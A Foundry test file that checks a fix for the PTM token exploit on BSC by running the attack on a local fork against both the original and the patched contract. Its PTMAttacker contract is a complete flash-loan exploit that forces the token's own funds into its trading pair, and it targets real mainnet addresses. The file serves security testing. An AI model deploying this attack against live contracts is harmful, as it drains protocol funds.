// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for PTM (Phoenix To Moon), BSC, March 2025.
//
// The fix (patch/fix.diff): PTM.addLiquidity(uint256,uint256) changes from `public` to
// `internal`. Its only legitimate caller, the internal swapAndLiquify(), still adds the
// fee liquidity; nobody outside can make the router pull PTM's own PTM and USDT into the
// pair. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/PTM.sol) compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-03-PTM_exp --match-path test/PTM_patch.sol -vv

address constant PTM_TOKEN = 0x2E13771622b967e9aFBf0Dc6C7736C6b7544b0b7;
address constant USDT_TOKEN = 0x55d398326f99059fF775485246999027B3197955;
address constant PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant PANCAKE_V3_USDT_USDC_POOL = 0x92b7807bF19b7DDdf89b706143896d05228f3121;
address constant PTM_USDT_PAIR = 0xfb0e91DeB4A8d6a4CeB46b877034F5908F5c48Bf;
address constant LP_REC = 0x2e03638e567858446c6D262d88b98BE180c20740; // PTM.lpRec at the fork block

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPTMMin is IERC20Min {
    function addLiquidity(uint256 tokenAmount, uint256 usdtAmount) external;
    function lpRec() external view returns (address);
    function numTokensSellToAddToLiquidity() external view returns (uint256);
    function swapAndLiquifyEnabled() external view returns (bool);
}

interface IRouterMin {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IV3PoolMin {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

/// The attack from test/PTM_exp.sol (ContractTest.testExploit / pancakeV3FlashCallback),
/// moved into its own contract so it can run against both versions. Same calls, same amounts.
contract PTMAttacker {
    uint256 private constant FLASH_AMOUNT = 70_000 ether;
    IERC20Min private constant usdt = IERC20Min(USDT_TOKEN);
    IPTMMin private constant ptm = IPTMMin(PTM_TOKEN);
    IRouterMin private constant router = IRouterMin(PANCAKE_ROUTER);

    function run() external {
        (bool success,) = PANCAKE_V3_USDT_USDC_POOL.call(
            abi.encodeWithSignature("flash(address,uint256,uint256,bytes)", address(this), FLASH_AMOUNT, 0, "")
        );
        require(success, "flash failed");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == PANCAKE_V3_USDT_USDC_POOL, "pool only");

        usdt.approve(PANCAKE_ROUTER, type(uint256).max);
        ptm.approve(PANCAKE_ROUTER, type(uint256).max);

        address[] memory buyPath = new address[](2);
        buyPath[0] = USDT_TOKEN;
        buyPath[1] = PTM_TOKEN;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            FLASH_AMOUNT, 0, buyPath, address(this), block.timestamp
        );

        uint256 contractPtm = ptm.balanceOf(PTM_TOKEN);
        uint256 contractUsdt = usdt.balanceOf(PTM_TOKEN);
        ptm.addLiquidity(contractPtm, contractUsdt);

        address[] memory sellPath = new address[](2);
        sellPath[0] = PTM_TOKEN;
        sellPath[1] = USDT_TOKEN;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            ptm.balanceOf(address(this)), 0, sellPath, address(this), block.timestamp
        );

        usdt.transfer(PANCAKE_V3_USDT_USDC_POOL, FLASH_AMOUNT + fee0);
    }
}

contract PTMPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x2e13771622b967e9afbf0dc6c7736c6b7544b0b7.hex";
    bytes32 constant SALT = keccak256("PTM_patch");

    IERC20Min constant usdt = IERC20Min(USDT_TOKEN);
    IPTMMin constant ptm = IPTMMin(PTM_TOKEN);
    IERC20Min constant lp = IERC20Min(PTM_USDT_PAIR);
    IRouterMin constant router = IRouterMin(PANCAKE_ROUTER);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 47_224_908);
        vm.label(PTM_TOKEN, "PTM");
        vm.label(USDT_TOKEN, "USDT");
        vm.label(PANCAKE_ROUTER, "Pancake Router");
        vm.label(PANCAKE_V3_USDT_USDC_POOL, "Pancake V3 USDT/USDC Pool");
        vm.label(PTM_USDT_PAIR, "PTM/USDT Pair");
        vm.label(LP_REC, "PTM lpRec");
    }

    function _applyPatch() internal {
        vm.etch(PTM_TOKEN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack nets > 550 USDT, paid for with the PTM
    /// contract's own accumulated USDT, which is forced into the pair.
    function test_vulnerable_exploitProfits() public {
        PTMAttacker attacker = new PTMAttacker{salt: SALT}();
        uint256 ptmUsdtBefore = usdt.balanceOf(PTM_TOKEN);
        attacker.run();
        uint256 profit = usdt.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: PTM contract USDT before", ptmUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: PTM contract USDT after", usdt.balanceOf(PTM_TOKEN), 18);
        assertGt(profit, 550 ether, "vulnerable PTM should be exploitable");
        assertLt(usdt.balanceOf(PTM_TOKEN), ptmUsdtBefore, "PTM's own USDT was pushed into the pair");
    }

    /// The same attack against the patched PTM reverts; PTM keeps its fee balances and the
    /// pair and the attacker are unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        PTMAttacker attacker = new PTMAttacker{salt: SALT}();

        uint256 ptmPtmBefore = ptm.balanceOf(PTM_TOKEN);
        uint256 ptmUsdtBefore = usdt.balanceOf(PTM_TOKEN);
        uint256 pairUsdtBefore = usdt.balanceOf(PTM_USDT_PAIR);
        uint256 pairPtmBefore = ptm.balanceOf(PTM_USDT_PAIR);
        uint256 lpRecBefore = lp.balanceOf(LP_REC);

        vm.expectRevert(bytes("flash failed"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDT", usdt.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: PTM contract USDT (kept)", usdt.balanceOf(PTM_TOKEN), 18);
        emit log_named_decimal_uint("patched: PTM contract PTM (kept)", ptm.balanceOf(PTM_TOKEN), 18);
        assertEq(usdt.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(ptm.balanceOf(PTM_TOKEN), ptmPtmBefore, "PTM keeps its fee PTM");
        assertEq(usdt.balanceOf(PTM_TOKEN), ptmUsdtBefore, "PTM keeps its fee USDT");
        assertEq(usdt.balanceOf(PTM_USDT_PAIR), pairUsdtBefore, "pair USDT unchanged");
        assertEq(ptm.balanceOf(PTM_USDT_PAIR), pairPtmBefore, "pair PTM unchanged");
        assertEq(lp.balanceOf(LP_REC), lpRecBefore, "no LP minted");

        // A direct outside call to the old selector reverts too.
        vm.expectRevert();
        ptm.addLiquidity(1, 1);
    }

    /// The fee machinery still works: an honest sell triggers swapAndLiquify(), which calls
    /// the now-internal addLiquidity() and mints protocol LP to lpRec.
    function test_patched_sellStillAddsFeeLiquidity() public {
        _applyPatch();
        assertEq(ptm.lpRec(), LP_REC);
        // swapAndLiquifyEnabled (PTM slot 10, alone in its slot) is set to true by the
        // constructor and is still 1 on chain (eth_getStorageAt). The attack never reads it, so
        // the sparse anvil_state.json does not hold it and it would read as false here.
        vm.store(PTM_TOKEN, bytes32(uint256(10)), bytes32(uint256(1)));
        assertTrue(ptm.swapAndLiquifyEnabled());
        address user = makeAddr("user");
        // Large enough that the buy's 0.5% liquidity fee lifts PTM's own balance over
        // numTokensSellToAddToLiquidity, so the next sell runs swapAndLiquify().
        deal(USDT_TOKEN, user, 5_000 ether);

        vm.startPrank(user);
        usdt.approve(PANCAKE_ROUTER, type(uint256).max);
        ptm.approve(PANCAKE_ROUTER, type(uint256).max);

        address[] memory buyPath = new address[](2);
        buyPath[0] = USDT_TOKEN;
        buyPath[1] = PTM_TOKEN;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(5_000 ether, 0, buyPath, user, block.timestamp);
        uint256 bought = ptm.balanceOf(user);
        assertGt(bought, 0, "user bought PTM");

        uint256 ptmFeeBefore = ptm.balanceOf(PTM_TOKEN);
        assertGe(ptmFeeBefore, ptm.numTokensSellToAddToLiquidity(), "fee balance is over the swap threshold");
        uint256 lpRecBefore = lp.balanceOf(LP_REC);

        address[] memory sellPath = new address[](2);
        sellPath[0] = PTM_TOKEN;
        sellPath[1] = USDT_TOKEN;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(bought / 2, 0, sellPath, user, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: user USDT after selling half", usdt.balanceOf(user), 18);
        emit log_named_decimal_uint("patched: lpRec LP minted by swapAndLiquify", lp.balanceOf(LP_REC) - lpRecBefore, 18);
        assertGt(usdt.balanceOf(user), 0, "user received USDT for the sell");
        assertGt(lp.balanceOf(LP_REC), lpRecBefore, "swapAndLiquify added fee liquidity to lpRec");
        assertLt(ptm.balanceOf(PTM_TOKEN), ptmFeeBefore, "fee PTM was used for the liquidity");
    }
}
